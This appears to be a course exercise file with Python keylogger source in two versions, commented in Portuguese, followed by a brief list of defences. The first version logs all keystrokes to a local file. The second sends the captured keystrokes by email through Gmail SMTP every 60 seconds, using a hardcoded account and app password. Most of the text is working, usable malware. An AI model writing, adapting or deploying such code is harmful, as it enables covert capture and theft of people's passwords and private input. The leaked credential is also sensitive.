# Keyloger

#KEYLOGER

from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift, 
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l, 
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l, 
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}

def on_press(key):
    try:
        # se for uma tecla "normal" (letra, número, símbolo)
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)

    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}]")
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()


#KEYLOGER_EMAIL

from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#CONFIGURAÇÕES DE E-MAIL
EMAIL_ORIGEM = "testescursocybersec@gmail.com"
EMAIL_DESTINO = "testescursocybersec@gmail.com"
SENHA_EMAIL = "tffw vpwz bqwz jrbo"  # Use uma senha de app para maior segurança

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'Dados capturados do Keylogger'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server =  smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar email", e)

        log = ""  
        
    # Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()
    
def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass  # Ignorar outras teclas

# Inicia o keyloger e o envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()

#Reflexão sobre Defesa
Antivírus: Software que detecta e remove malwares com base em assinaturas e comportamento.

Firewall: Controla o tráfego de rede, bloqueando conexões suspeitas.

Sandboxing: Executa programas em ambiente isolado para análise segura.

Conscientização do Usuário: Treinamento para reconhecer phishing, downloads suspeitos e práticas seguras.

Práticas recomendadas: Atualizações regulares, senhas fortes e backups frequentes.
